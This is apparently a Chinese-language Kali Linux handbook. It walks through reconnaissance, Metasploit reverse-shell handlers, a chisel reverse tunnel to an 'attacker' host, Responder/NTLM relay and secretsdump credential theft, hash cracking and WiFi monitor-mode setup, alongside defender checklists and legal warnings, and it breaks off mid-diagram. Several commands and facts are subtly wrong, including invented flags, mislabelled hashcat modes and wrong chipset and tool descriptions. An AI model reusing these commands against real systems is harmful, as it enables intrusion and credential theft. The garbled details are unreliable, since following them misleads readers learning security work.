---
title: Kali Linux 操作手册 · 用途、场景与攻防技巧
date: 2026-12-02
permalink: 2026/12/02/2026-12-02-Kali-Linux-操作手册/
subtitle: 从「Kali 是什么」到无线攻防、数字取证与逆向工程的完整实战手册，全部以自有靶场与书面授权为前提
categories:
  - 技术手册
tags:
  - Kali
  - 渗透测试
  - 网络安全
  - 攻防
  - 取证
  - 逆向工程
  - 应急响应
  - 无线安全
  - 靶场
  - 虚拟机
  - 技术手册
---
# Kali Linux 操作手册 · 用途、场景与攻防技巧

> **本文定位**：一份自用的 Kali Linux 实战手册。既有 Kali 是什么、能干什么、适合什么场景（正向/反向都写），也有具体到命令的攻防技巧，全部以「自有靶场 / 已获书面授权」为前提。
> **一句话**：Kali 不是「黑客软件商店」，它是**把渗透测试全流程工具链打包成一张 ISO 的工程师工作台**——价值不在于「能黑」，而在于「能在一台机器上复现攻击链，从而知道该怎么防」。

---

## 目录

1. [Kali 是什么](#一、Kali-是什么)
2. [它能做什么（能力地图）](#二、它能做什么（能力地图）)
3. [应用场景：正向 / 反向](#三、应用场景：正向-反向)
4. [攻防技巧：信息收集](#四、攻防技巧：信息收集)
5. [攻防技巧：漏洞验证与利用](#五、攻防技巧：漏洞验证与利用)
6. [攻防技巧：凭据、横向与持久化](#六、攻防技巧：凭据、横向与持久化)
7. [攻防技巧：无线、流量与中间人](#七、攻防技巧：无线、流量与中间人)
8. [攻防技巧：Web 与数据库](#八、攻防技巧：Web-与数据库)
9. [攻防技巧：取证、应急与逆向](#九、攻防技巧：取证、应急与逆向)
10. [本机靶场实况与操作规范](#十、本机靶场实况与操作规范)
11. [防御方视角的对应清单](#十一、防御方视角的对应清单)
12. [安全边界与法律红线](#十二、安全边界与法律红线)
13. [常用速查表](#十三、常用速查表)

---

## 一、Kali 是什么

### 1.1 定义与血统

- **来源**：Offensive Security（现由 Kali Linux 团队维护）于 2006 年从 BackTrack 演化而来。
- **定位**：面向 **IT 安全与渗透测试** 的 Debian 派生发行版，全系滚动更新（`kali-rolling`）。
- **包数量**：仓库含约 2000+ 工具包（`apt` 源为 `http.kali.org/kali kali-rolling main contrib non-free non-free-firmware`）。
- **设计哲学**：**滚动更新 + 工具集中化 + 默认关闭部分服务**。它假设你会用 `apt` 管版本，用命令行管一切。

### 1.2 与普通 Linux 桌面版的差别

| 维度 | Kali | Ubuntu/Debian 桌面版 |
|---|---|---|
| 定位 | 攻防测试工作台 | 通用开发/办公 |
| 包来源 | Kali 专用仓库（滚动） | Debian/Ubuntu 官方 |
| 无线网卡支持 | 内置驱动与固件补丁，合法规避 | 通常不预置 |
| 默认服务 | 多为 disabled（ssh/Apache 等按需自启） | 常规桌面服务 |
| 磁盘布局 | 单分区为主，无 swap 传统设计 | 标准 |
| 目标用户 | 红队 / 蓝队 / 安全工程师 / 合规审计 | 所有人 |

**一句话**：普通 Linux 是「战场上的士兵」，Kali 是「一整套带武器的补给站 + 弹药清单」。你拿普通 Linux 也能用安全工具，但要一个个编译踩坑；Kali 把这件事变成 `apt install`。

### 1.3 版本认知（重要）

Kali **不叫「Kali Linux 2024.1」这种固定版本号**，它是滚动发行版。官方每年发布的是**镜像快照**（`2024.1` / `2024.2` 等），而系统内部 `VERSION_ID` 永远是 `kali-rolling`。

本机实测：

```bash
$ cat /etc/os-release | head -5
PRETTY_NAME="Kali GNU/Linux Rolling"
VERSION_ID="2024.3"
VERSION_CODENAME=kali-rolling

$ uname -a
Linux kali-linux-2024-2 6.8.11-arm64 #1 SMP Kali 6.8.11-1kali2 (2024-05-30) aarch64 GNU/Linux
```

**读法**：`2024.3` 是内核元包版本，`kali-rolling` 是滚动标识，`6.8.11-arm64` 是实际内核 —— 三者含义不同，别混。

---

## 二、它能做什么（能力地图）

按渗透测试生命周期重新组织，比按工具名罗列更有用。

### 2.1 阶段一：侦察（Recon）

| 能力 | 代表工具 | 说明 |
|---|---|---|
| 主机发现 / 端口扫描 | `nmap` | ICMP/ARP/SYN/ACK/UDP 全套扫描模式 + NSE 脚本引擎 |
| DNS 侦察 | `dig`, `dnsrecon`, `fierce` | 区域传送、AXFR、子域爆破、NS 记录 |
| 子域名收集 | `subfinder`, `amass`, `assetfinder` | 被动 + 主动多源聚合 |
| Web 目录爆破 | `gobuster`, `dirsearch`, `ffuf`, `dirb` | 字典 + 通配符 + 状态码过滤 |
| OSINT | `theHarvester`, `maltego`, `Sherlock` | 邮箱/域名/用户名关联 |
| 社工信息 | `emailfinder`, `h8mail` | 邮箱泄露库检索 |

### 2.2 阶段二：漏洞扫描

| 能力 | 代表工具 | 说明 |
|---|---|---|
| 综合扫描器 | `Nessus`, `OpenVAS`, `Nikto` | Nessus 商业版最强；OpenVAS 开源替代；Nikto 查 Web 常见问题 |
| 模板化扫描 | `nuclei` | 基于模板（POC）的快速漏洞验证，社区模板上万条 |
| Web 专用扫描 | `wpscan`, `joomscan`, `droopescan` | WordPress/Joomla/Drupal 专项 |
| CVE 匹配 | `searchsploit`, `exploitdb` | 本地漏洞库映射，**离线可用**（这在断网靶场是刚需） |

### 2.3 阶段三：利用（Exploitation）

| 能力 | 代表工具 | 说明 |
|---|---|---|
| 通用框架 | `Metasploit Framework` | 6000+ 模块：payload / exploit / encoder / scanner / auxiliary 一体化 |
| 手工利用库 | `Exploit-DB`, `Packet Storm` | Python/Ruby/Perl 的可读 POC，学习价值最高 |
| Web 自动化 | `sqlmap`, `commix`, `xsser` | SQL 注入、命令注入、XSS 自动化验证 |
| 二进制利用 | `gdb`, `pwntools`, `ROPgadget`, `checksec` | 栈溢出、格式化字符串、ROP 链构造 |
| 提权 | `linux-exploit-suggester`, `LinPEAS`, `GTFOBins` | SUID/内核/服务权限配置找提权路径 |

### 2.4 阶段四：后渗透（Post-Exploitation）

| 能力 | 代表工具 | 说明 |
|---|---|---|
| C2 框架 | `Metasploit`, `Sliver`, `Cobalt Strike`（商业） | Meterpreter 是最经典的会话管理 |
| 隧道 / 代理 | `chisel`, `ligolo-ng`, `ssh -D`, `gost` | 内网穿透、代理转发，**攻防两端都能用** |
| 横向移动 | `impacket`, `crackmapexec/NetExec`, `responder`, `bloodhound` | AD/Windows 环境攻击链主力 |
| 提权 / 凭证 | `linpeas`, `GTFOBins`, `secretsdump.py` | Linux 与 AD 凭证提取 |
| 持久化 | `metasploit` persistence 模块, `systemd`/`cron`/`rc.local` | ⚠️ 仅限授权环境 |

### 2.5 阶段五：无线与物理层

| 能力 | 代表工具 |
|---|---|
| 监听与握手 | `airmon-ng`, `airodump-ng`, `hcxdumptool`, `wireshark` |
| 破解握手 | `aircrack-ng`, `hashcat`（`-m 2500`） |
|  Rogue AP | `hostapd`, `airbase-ng`, `bettercap`, `evil-twin` |
| 关联攻击 | `airgeddon`, `mkarms`, `karma`（`impacket-karmaSMB`） |
| 蓝牙 / NFC / RFID | `bluetoothctl`, `nfc-tools`, `proxmark3`, `rfid` |

### 2.6 阶段六：流量与中间人

| 能力 | 代表工具 |
|---|---|
| 抓包分析 | `wireshark`, `tshark`, `tcpdump`, `termux`/`ttyd` + `netcat` |
| MITM 代理 | `mitmproxy`, `burpsuite`, `zaproxy`, `bettercap`, `ettercap` |
| ARP/DNS 欺骗 | `ettercap`, `bettercap`, `dsniff`, `scapy` |
| SSL 解密 | `sslstrip`（降级）、`mitmproxy`（证书信任） |
| 侧信道 | `bettercap`（BLE/WiFi 嗅探）、`rdssa`, `chipwhisperer`（硬件） |

### 2.7 阶段七：Web 与数据库

| 能力 | 代表工具 |
|---|---|
| 代理测试 | `burpsuite`, `zaproxy`, `nikto`, `wfuzz`, `ffuf` |
| 注入 | `sqlmap`, `gobuster`, `commix` |
| 爬虫 | `gospider`, `katana`, `dirhunt` |
| 数据库专项 | `sqlmap`, `mysql`, `psql`, `mongosh`, `redis-cli`, `nmap` 脚本 |
| 令牌 / JWT | `jwt_tool`, `hashcat -m 16500` |

### 2.8 阶段八：取证与逆向

| 能力 | 代表工具 |
|---|---|
| 文件/磁盘分析 | `foremost`, `sleuthkit`（`fls`/`icat`/`mmls`）, `testdisk`, `photorec`, `volatility3` |
| 内存取证 | `volatility3`, `rekall`, `memeanalysis` |
| 网络取证 | `wireshark`, `tcpdump`, `netstat`/`ss` |
| 逆向 | `radare2`/`rizin`, `ghidra`, `gdb`, `binwalk`, `checksec`, `retdec` |
| 密码学 | `hashcat`, `john the ripper`, `ciphercrack`, `crypto-cli` |
| 隐写 | `steghide`, `zsteg`, `outguess`, `binwalk` |

---

## 三、应用场景：正向 / 反向

> 这一节很重要。同一件事，**场景不同，合法性完全不同**。工具是中性的，**授权是决定性的**。

### 3.1 正向场景（授权内、可放心做）

**① 自有靶场与渗透测试演练**
- CTF（capture the flag）：攻防赛、夺旗赛、攻防演练（AWD）
- 靶场平台：Metasploitable、DVWA、Juice Shop、WebGoat、VulnHub、HTB、TryHackMe
- 本机 Kali 就是这种靶场定位（详见第十节）

**② 企业授权渗透测试**
- 甲方签了渗透测试合同（范围、时段、IP 段、禁止项都写清楚）
- 测试报告交付是**成果物**，不是「黑进去了」的炫耀
- 例行：季度渗透、上线前安全评估、护网行动（红队）

**③ 安全运维与蓝队日常**
- 自有资产自查：端口暴露面、弱口令、过期组件扫描
- 漏洞复现：拿到 CVE 编号 → 在自己的环境里复现 → 验证补丁是否真修好了
- 应急响应：机器已被入侵，用同一套工具回溯攻击者怎么进来的

**④ 安全教学与培训**
- 本科/职教课程实训（ Kali 是现成的实验环境）
- 认证备考：CEH / OSCP / eJPT / PNPT 的实操环境
- 内部工作坊：钓鱼演练、红蓝对抗

**⑤ 合规审计与取证**
- 司法取证、离职审计、事件复盘（**需委托书/授权书**）

**⑥ 产品安全研究**
- 漏洞研究（合法披露流程内）
- CTF / 安全众测
- 厂商安全响应团队（VRT）

### 3.2 反向场景（不可做，或必须极其谨慎）

**❌ 明确禁止**

| 场景 | 为什么危险 |
|---|---|
| 未授权扫描他人 IP / 服务器 | 「未授权访问」在多国均构成犯罪（中国《刑法》285 条、《网络安全法》47 条；美国 CFAA） |
| 扫描公网大段 IP「碰运气」 | 几乎必然踩到他人资产，且会被溯源 |
| 用 Kali 生成的勒索/僵尸网络工具打生产 | 直接造成事故与刑事风险 |
| 破解他人账号、撞库、盗取数据 | 盗窃罪 / 侵犯公民个人信息 |
| 社工、钓鱼真实个人（尤其非同事） | 可能触犯诈骗、侵犯隐私、个人信息保护法 |
| 规避检测用于作恶（免杀、混淆、持久化隐蔽） | 从「安全研究」跨到「恶意软件制作」 |

**⚠️ 灰色地带（必须先拿书面授权 + 明确边界）**

- 渗透测试第三方 SaaS / 云托管服务（授权范围常不含云底层）
- 家庭/办公 WiFi 测试（涉及邻居网络、ISP）
- 物理安全测试（尾随、Badge、锁芯）→ 许多州法对未授权物理入侵同样入罪
- 无线嗅探：即使你只想「看邻居用了什么加密」，扫描行为本身可能违法
- 内部同事设备：工单不等于授权，**要系统管理员的书面授权**

**🔑 授权书该包含什么**

1. 目标资产清单（精确到 IP / 域名 / 序列号）
2. 允许的技术手段（能否 DoS、能否社工、能否无线、能否物理）
3. 明确禁止项（通常含 DoS、社工、破坏性操作、越界访问第三方系统）
4. 时间窗口（开始/结束，精确到时）
5. 责任边界（数据泄露如何处置、发现漏洞后是否继续）
6. 应急联系人
7. 数据处理与销毁要求
8. 签署人具备的授权层级（关键：得是资产 Owner 或其上级）

---

## 四、攻防技巧：信息收集

> 原则：**信息收集占渗透测试 70% 的工作量**。攻方收集得越全，防守方盲区越小。

### 4.1 网络层：nmap

```bash
# 快速发现同网段存活主机（ARP 扫描，需同网段）
sudo nmap -sn -PR 192.0.2.0/24

# 主机发现 + 端口 + 服务版本 + 默认脚本（最常用的一把梭）
sudo nmap -sS -sV -O -A -p- --min-rate 1000 <TARGET>

# TCP 连接扫描（无需 root，隐蔽性较好但慢）
nmap -sT -sV -p 80,443,22,3389,3306,8080 <TARGET>

# UDP 扫描（极慢，务必收窄）
sudo nmap -sU --top-ports 50 --min-rate 500 <TARGET>

# 特定脚本：SMB 枚举、匿名登录、域信息
sudo nmap -p 445 --script=smb-enum-shares,smb-enum-users,smb-os-discovery,smb2-security-mode <TARGET>
sudo nmap -p 139 --script=smb-enum-shares <TARGET>

# SMB 签名是否强制（域渗透关键前置判断）
sudo nmap -p 445 --script=smb2-time --script-args 'msf=ms09-50' <TARGET>

# Web 常用枚举脚本
sudo nmap -p 80 --script=http-enum,http-headers,http-methods,http-title <TARGET>

# 漏洞脚本速查（本地库，离线可用）
ls /usr/share/nmap/scripts/ | grep -i vuln | head -30

# 输出 XML 供后续工具消费
sudo nmap -oX scan.xml -sV -sC <TARGET>
```

**攻方技巧**
- 扫描节奏控制：`--min-rate` 太快会被 IDS 抓到，太慢会拖时间。**内网快、外网慢**。
- 拆成多轮：先 `-sn` 摸清存活，再针对性 `-sV`，别一上来 `-p- -A` 硬扫。
- 源 IP 伪装只在授权的内网做；跨网段 ARP 扫描无效（不在同一二层域）。

**守方技巧**
- **暴露面管理**：所有对外可扫到的端口都是资产，无论你认不认。
- 定期用同一把 `nmap` 跑一遍自己的公网 IP，结果应是**预期内的**。
- 关键：把「扫描结果」纳入变更管理 —— 新出现的端口必须有人认领。

### 4.2 DNS 与子域名

```bash
# 区域传送尝试（能拿到就等于拿到整个域的地图）
dig axfr example.com @ns1.example.com
dnsrecon -d example.com -a

# 暴力枚举子域
for d in www mail dev test api staging admin portal vpn; do
  host $d.example.com; done

# 使用 SecLists 字典大规模枚举
dnsrecon -d example.com -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt

# 反查 PTR
dig -x 1.2.3.4

# SPF / DMARC 邮件安全配置审计（钓鱼防御相关）
dig example.com TXT +short
```

### 4.3 Web 枚举与指纹

```bash
# gobuster：目录/文件枚举，支持通配符
gobuster dir -u https://target.com -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -x php,html,txt,bak -t 50 --no-error

# ffuf：更灵活的 Fuzz
ffuf -u https://target.com/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc all -fc 404

# 参数 fuzz
ffuf -u https://target.com/page -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -mc all -fc 404

# Wappalyzer 风格指纹
httpx -title -tech-detect -status-code -web-server <TARGET>       # 项目自带的 httpx
nikto -h https://target.com -C all
```

### 4.4 OSINT

```bash
# 域名邮箱与用户名收集
theHarvester -d example.com -b all -f output.html

# GitHub 泄露密钥扫描（在自己代码库上做）
git clone https://github.com/trufflesecurity/trufflehog.git
trufflehog filesystem . --only-verified

# 员工邮箱格式枚举 → 用于社工前置
theHarvester -d example.com -b linkedin
```

**防守方对应**：注册信息、证书透明日志（CT Log）、被动 DNS 都在持续暴露你的资产。看攻击者能看到什么，就知道你该收什么。

---

## 五、攻防技巧：漏洞验证与利用

### 5.1 Metasploit：最成熟的一体化框架

```bash
msfconsole -q                       # 静默启动
msfconsole -q -x "use exploit/...; set RHOSTS ...; run"   # 批处理
```

**标准流程**

```
msf6> search type:exploit name:smb                    # 找模块
msf6> use exploit/multi/handler
msf6> set PAYLOAD windows/meterpreter/reverse_tcp
msf6> set LHOST 198.51.100.5
msf6> set RHOSTS <TARGET>
msf6> run
```

**攻击者常用姿势**
- `multi/handler` 收 shell；`reverse_https` 比 `reverse_tcp` 更能过简单出网策略
- `auxiliary/scanner/*` 做枚举：`smb_enum_shares`、`smb_enum_users`、`ssh_enum`
- `exploit/*` 后接 `post/*` 做提权与横向
- **Pivoting**：`exploit/ssh/ssh_tunnel` 或 `networking/socks4_proxy`（`use auxiliary/proxy/socks4` → `set SRVPORT`）

**防守方对应**
- `searchsploit` 搜本地 POC，与 Metasploit 交叉验证
- **看 `exploitdb` 的历史记录**：一条 exploit 的诞生时间往往等于某个产品的真实暴露窗口
- 检测：出网连接异常、SMB 命名管道异常（`\\pipe\\`）、服务创建行为

### 5.2 手工 POC：学习价值的最高区

```bash
searchsploit <关键词>          # 搜本地 exploitdb
searchsploit -t <TARGET>
locate *.py | grep -i <关键词>

# CVE → 利用链
searchsploit CVE-2021-44228     # Log4Shell
searchsploit CVE-2020-1472      # Zerologon
```

**为什么必须手工做一遍**：Metasploit 是「自动门」，手工 POC 是「锁芯」。**只会用框架的人，修不好被绕过的门**。

### 5.3 二进制利用流程（Web/后端安全基础功）

```bash
file ./target
checksec --file=./target          # NX / PIE / RELRO / Canary
strings ./target | head -50
./target
gdb ./target
  (gdb) checksec
  (gdb) info functions
  (gdb) disas main
  (gdb) run
  (gdb) x/20x $rsp
```

**现代缓解措施（防守方最该关心）**
| 机制 | 作用 | 攻方要绕过的方式 |
|---|---|---|
| NX（DEP） | 栈不可执行 | ROP |
| PIE | 地址随机化 | 信息泄露（格式化串等） |
| Canary | 栈溢出检测 | 逐字节爆破 |
| RELRO | GOT 不可写 | 覆盖其他目标（`__malloc_hook` 等） |
| CET / Shadow Stack | 控制流完整性 | 较难绕过 |

> 结论：**防守方开启全部缓解措施后，堆利用复杂度大幅上升**。这正是「关掉 ASLR/Canary 只在本地靶场做」的原因。

---

## 六、攻防技巧：凭据、横向与持久化

> ⚠️ 本节内容仅用于**自有环境**或**有书面授权的目标**。Windows/AD 部分同样适用法律。

### 6.1 口令与哈希破解

```bash
# john：字典 + 规则
john --wordlist=/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt hashes.txt
john --show hashes.txt
john --rules --wordlist=rockyou.txt hashes.txt      # 组合规则，威力大

# hashcat：GPU 加速，模式选择是关键
hashcat -h
hashcat -m 0 hashes.txt rockyou.txt          # MD5
hashcat -m 100 hashes.txt rockyou.txt        # NTLM
hashcat -m 1310 hashes.txt rockyou.txt       # Kerberos TGT (AS-REP)
hashcat -m 16500 hashes.txt rockyou.txt      # JWT
hashcat -m 2500 handshake.cap rockyou.txt    # WPA/WPA2 握手
hashcat -m 3200 hashes.txt rockyou.txt       # Kerberos 2k
hashcat --show

# 快速审计本机弱口令（防守向）
sudo grep -E ':[^:]*:[^:]*$' /etc/shadow | awk -F: 'length($2)<20 {print $1}'
```

**防守对应**
- 禁用弱口令 + 强制复杂度 + **禁用 `svc`/`sa` 等服务账号远程登录**
- 定期用 `john`/`hashcat` 跑一遍自己的哈希库 —— 能被离线爆破的哈希，等于没有密码
- NTLM 是最大的坑：**禁用 NTLM、启用 SMB 签名**（Zerologon 前提）

### 6.2 Active Directory / Windows 横向

```bash
# impacket 全家桶
impacket-GetUserSPN <DOMAIN>/<user>:<pass>@<DC> -dc-ip <DC>
impacket-GetNPUsers <DOMAIN> -dc-ip <DC>
impacket-Get-GPPPassword <DC>
impacket-atexec -dc-ip <DC> -u user -p pass <HOST> cmd.exe
impacket-smbserver -smb2support . <SMB2SVC_NAME>       # 伪造 SMB 服务，拿到 NTLMv2 hash
impacket-ntlmrelayx -smb2support -tlmigntlmssp -i -I <INTERFACE>
impacket-wmic -dc-ip <DC> -u user -p pass
impacket-secretsdump <DOMAIN>/<user>:<pass>@<DC>

# Responder：毒化 LLMNR/NBT-NS/mDNS
sudo responder -I eth0 -A -v
# 攻击完成后机器上会留下 Responder.db（重要取证线索）

# BloodHound（数据收集与关系图）
# sharpHound / SharpHoundCollector.exe → BloodHound 分析 AD 攻击路径

# NetExec（旧 crackmapexec）
netexec <DC> -u user -p pass --shares
netexec <DC> -u user -p pass --sam
netexec <DC> -u user -p pass --winrm
```

**核心攻击链（攻击者视角）**

```
Kerberos 预认证关闭 → AS-REP Roast → TGT
   ↓
BloodHound 找最短提权路径
   ↓
委派滥用（Kerberoasting / 无约束委派）
   ↓
凭据 → 横向 → 域管
```

**防守对应（按优先级）**
1. **关闭 NTLM**（优先 SMB 签名 + 禁用 NTLMv1）
2. 强制 SMB 签名（防 SMB 签名绕过型攻击）
3. 关闭 LDAP 匿名绑定、关闭 SMB 匿名访问
4. 开启 LDAP 签名与通道绑定（防中继）
5. 禁用 `SeTrustDelegation` 类委派滥用配置
6. 部署 LLMNR/NBT-NS 关闭与 DNS 防护
7. 开启 WDAC / AppLocker / Defender for Credential

### 6.3 Linux 提权

```bash
# 自动枚举
./linpeas.sh
./linux-smart-enumeration.sh

# 手工检查清单
find / -perm -4000 -type f 2>/dev/null        # SUID
find / -perm -2000 -type f 2>/dev/null        # SGID
cat /etc/crontab; cat /etc/cron.d/*           # 定时任务
systemctl list-timers                          # systemd timer
find / -writable -type f 2>/dev/null | head   # 可写文件
docker.sock 存在？→ 直接接管宿主
sudo -l                                       # 提权路径
```

**GTFOBins**：攻击者用「合法命令的 abusable 特性」绕过 sudo 白名单（如 `find`、`vim`、`awk`、`cp`）；防守方则要用它**审计 sudoers 规则**是否给了危险命令。

### 6.4 隧道与代理（攻防两用）

```bash
# SSH 动态代理（最常用、最隐蔽）
ssh -D 1080 -N -f user@target
curl --proxy socks5h://127.0.0.1:1080 http://internal-host/

# SSH 本地/远程端口转发
ssh -L 8080:internal-host:80 user@target
ssh -R 9000:localhost:9000 user@target

# chisel（TCP/UDP over HTTP）
chisel server --reverse --port 8080
chisel client attacker:8080 R:1080:socks

# ligolo-ng（更现代的双向隧道）
# 服务端
./ligolo-proxy -selfcert -target 127.0.0.1:443
# 客户端
./ligolo -T -S proxy:443 -tunnel 0.0.0.0:1080:127.0.0.1:1080
```

**防守检测**
- 出网连接日志里出现非常规端口、且流量有规律心跳
- 进程树出现 `ssh -D`、`chisel` 等命令行特征
- 内网主机突然具备访问非业务网段的路由能力

---

## 七、攻防技巧：无线、流量与中间人

### 7.1 无线攻防：从物理层到 WPA3

> **前提声明**：本节所有命令仅用于**自有网络、CTF/靶场、或有书面授权的测试环境**。
> 无线嗅探即使「只看不破」，对邻居网络也可能在多国违法（中国《刑法》285/286 条、CFAA、
> 各国电信法均有规制）。**授权书必须写明：资产标识（SSID/BSSID/频段）、时间窗口、
> 允许的手段（监听/握手/注入/Rogue AP）、禁止项（DoS、社工、撞库、横向）、应急联系人。**

#### 7.1.0 先建立分层认知：802.11 帧的三种类型

无线攻防的一切动作，都可以归到「**让某类帧在空气中多出现一次**」。搞懂这层，
后面所有工具的用法就是自然推论，不必死记命令。

| 帧类型 | 用途 | 关键子类型 | 安全含义 |
|---|---|---|---|
| **管理帧** Management | AP 宣告与连接建立 | Beacon(0x8)/ProbeReq(0x4)/ProbeResp(0x5)/Auth(0x0)/Assoc(0x1)/**Deauth(0xC)**/**Disassoc(0xA)** | **默认明文、无加密**，是所有「强制断连」攻击的载体 |
| **控制帧** Control | 链路层确认与保活 | ACK/RTS/CTS/BlockAck | 常用于去认证洪水（DoS） |
| **数据帧** Data | 真正承载用户数据 | Data(0x8)/Qos Data | WPA2 用 CCMP 加密，**密钥派生自 PSK** |

**关键认知 1**：管理帧**永远不加密**。这意味着 802.11 的一个结构性缺陷是——攻击者可以对任意客户端「说」你该断开。`aireplay-ng -0` 就是干这个的。

**关键认知 2**：WPA2 的四次握手（EAPOL）在**数学上可离线验证**。攻击者抓到一次完整握手，
就能在本地无限次试密码而不需要在线连接——这就是「离线爆破」能成立的根本原因。

**关键认知 3**：WPA3 的 SAE（Simultaneous Authentication of Equals）**专门设计来杀死离线爆破**——
因为整个握手过程不泄露任何可离线验证的等价物。所以 WPA3 下「抓握手 → 爆破」这条路直接被堵死（见 7.1.6）。

#### 7.1.1 硬件前提：没有合适的网卡，一切命令都是空谈

无线攻防的**第一性约束不是法律，是硬件**。本手册所有无线命令在 Parallels 虚拟机里
**一条都跑不起来**，原因如下。

**本机实测事实（2026-12-02 复核）**

```bash
$ iw list
（空输出 —— 没有任何 wireless PHY 接口）

$ lsmod | grep -iE "wifi|wlan|mac80211|cfg80211"
cfg80211              843776  0
rfkill                 32768  3 cfg80211

$ ls /sys/class/net
eth0
lo
```

`cfg80211` 是**框架模块**，不等于有网卡；`/sys/class/net` 下只有 `eth0` 和 `lo`，
**本机不存在任何 wlan 接口**。Parallels 把物理机的无线网卡以「有线设备」形式透传
（表现为 `eth0`），MAC 前缀也带虚拟化特征，**无法进入 monitor 模式**。

**要真正做无线攻防，需要什么**

| 型号 | 芯片 | 监听模式 | 注入 | 备注 |
|---|---|---|---|---|
| **ALFA AWUS036NHA** | AR9271 | ✅ | ✅ | 经典首选，1 天线，驱动内置于 Linux，**开箱即用率最高** |
| ALFA AWUS036ACH | AR9271 | ✅ | ✅ | 双频 2.4G/5G，USB 2.0 |
| TP-Link TL-WN722N v1/v2 | AR9271 / RTL8188EBS | ✅ | ⚠️ v1 可，v2 需驱动 | ⚠️ **v1/v2 芯片不同**，v2 换芯片了，v3 换 RTL8188B1 |
| RTL8812AU / RTL8812BU | RTL8812AU | ✅ | ✅ | 双频，需**外置驱动**（见下），性能好，支持 802.11ac |
| 内置 MacBook 无线 | Broadcom/Intel | ⚠️ 有限 | ❌ | 注入几乎不可能，且驱动封闭 |
| Parallels 透传 | — | ❌ | ❌ | **本机情况** |

**RTL8812AU 驱动安装（ARM 机器上尤其容易踩坑）**

```bash
# Debian/Ubuntu/Kali 通用：内核头文件 + build-essential
sudo apt update
sudo apt install -y build-essential bc git

# 克隆 aircrack-ng 维护的 8812/8814 驱动（不要用 rtl8812au-aircrack 的老仓库）
sudo git clone https://github.com/aircrack-ng/rtl8812au-aircrack.git
cd rtl8812au-aircrack
sudo dkms add .
sudo dkms build rtl8812au-aircrack/$(ls /lib/modules/$(uname -r)/build | head -1)
sudo dkms install rtl8812au-aircrack/$(ls /lib/modules/$(uname -r)/build | head -1)
sudo modprobe 8812au

# 关闭驱动层硬件加密（否则抓到的帧是「假加密」，会干扰分析）
echo "options 8812au rtwair_mac80211=1" | sudo tee /etc/modprobe.d/8812au.conf
sudo modprobe -r 8812au && sudo modprobe 8812au
```

> **ARM 提醒**：本机是 `aarch64`。若后续在物理 ARM 机器（如 M 系列 Mac）上做，
> `dkms` 编译可能因内核头文件与工具链缺失失败。**最省事的路是直接买 AR9271 网卡**，
> 它在 Linux 上驱动是内核内置的，不需要任何编译。

**验证网卡是否真的能注入（关键一步，很多人跳过）**

```bash
sudo airmon-ng                      # 列出接口
sudo airmon-ng check                # 列出支持注入的接口 ← 关键
# 输出示例：
#   Network Interface  Mode  Injection  WPA 3 AP  wlan0   yes
#   ★ 若 Injection 列显示 "no"，该网卡只能监听，不能做 deauth/注入类攻击
```

#### 7.1.2 监听模式与信道侦察（侦察阶段）

**第一步：开监听模式**

```bash
sudo airmon-ng check                # 先看哪些接口能用
sudo airmon-ng start wlan0          # 通常生成 wlan0mon
iw dev                              # 确认模式：type monitor
sudo airmon-ng stop wlan0mon        # 用完记得关，避免干扰正常联网
```

**第二步：现场扫描（被动，不连接、不发探测请求）**

```bash
# 方式 A：airodump-ng 交互式（最常用）
sudo airodump-ng wlan0mon

# 方式 B：指定网卡 + 写文件（抓包同时进行）
sudo airodump-ng --write scan.pcapng --output-type pcap wlan0mon

# 方式 C：只扫 5GHz（避开 2.4G 拥挤）
sudo airodump-ng --band 5g wlan0mon

# 方式 D：自动化（一次做完全套：抓握手 + 破解）
sudo wifite -i wlan0mon
```

**读懂扫描结果的每一列**

```
 BSSID           PWR  CH  ENC  ESSID              CIPHER  MODE  AUTH
 AA:BB:CC:DD:EE:FF  -42  6  WPA  HomeWiFi           TKIP    WPA2  PSK
```

| 列 | 读法 | 攻防含义 |
|---|---|---|
| **BSSID** | AP 的 MAC | 精确定位目标；同 SSID 多 BSSID = 多 AP/漫游 |
| **PWR** | 信号强度 dBm | -30 极强（贴脸）→ -70 弱。**-50 以内才有抓握手的意义** |
| **CH** | 信道 | 2.4G 有 1/6/11 三个不重叠信道；5G 每个信道都可能 |
| **ENC** | 加密类型 | `WPA2`/`WPA3`/`WEP`/`OPN`（开放）—— **WEP=秒破，OPN=直接连** |
| **CIPHER** | 加密套件 | `TKIP`（WPA1 老套件，弱）> `CCMP`（AES，强）；**WPA3 必为 CCMP+SAE** |
| **MODE** | `Managed`/`Master` | `Master` 说明这个是 Rogue AP（他人伪造的） |
| **AUTH** | 认证方式 | `PSK`（预共享口令）/ `WPA3`（SAE）/ `MGT`（802.1X 企业认证） |

> **企业网（802.1X / AUTH=MGT）** 是另一条战线：没有预共享口令可爆破，攻击面转向
> **认证绕过（认证前报文处理漏洞）** 和 **证书钓鱼**。企业网 WPA3 部署率还很低，
> 不少仍是 WPA2-Enterprise —— 这本身就是一个重要发现。

**第三步：信道跳变问题（实操中最容易卡住的地方）**

AP 若配置了 1/6/11 轮换，固定监听一个信道会漏掉握手。两种解法：

```bash
# 解法 A：多信道并行（需要多网卡或虚拟接口）
sudo airmon-ng start wlan0                    # wlan0mon
sudo airmon-ng start wlan0 --channel 11        # 第二个虚拟接口
sudo airodump-ng wlan0mon wlan0mon1

# 解法 B：用专业被动扫描器自动跳信道（推荐，Kismet）
sudo kismet -c wlan0mon                        # 自动扫全信道，只被动监听
```

**第四步：用 tshark 直接读 Beacon（做资产台账/信道规划用）**

```bash
# 列出所有 AP 的 SSID / 信道 / 安全套件
tshark -r scan.pcapng -Y "wlan.fc.type_subtype==0x8" -T fields \
  -e wlan.ssid -e wlan_mgt.fixed.auth.alg.suite -e wlan.rsn.akms.type \
  | sort | uniq -c | sort -rn

# 统计 2.4G 各信道占用（判断该用哪个信道部署）
tshark -r scan.pcapng -T fields -e wlan_radio.channel | sort | uniq -c | sort -rn

# 找出开放网络（OPN）—— 这类是最大的漏洞面
tshark -r scan.pcapng -Y "wlan.rsn.akms.type==0" -T fields -e wlan.ssid -e wlan.bssid
```

#### 7.1.3 握手捕获：为什么一定要拿到「完整」的握手

**四次握手（EAPOL）全景**

```
STA (客户端)                          AP (接入点)
   │                                     │
   │──── M1 (ANonce) ───────────────────▶│   阶段1：挑战
   │                                     │
   │◀─── M2 (SNonce + MIC + PMKID) ──────│   阶段2：响应  ★ 离线爆破的支点
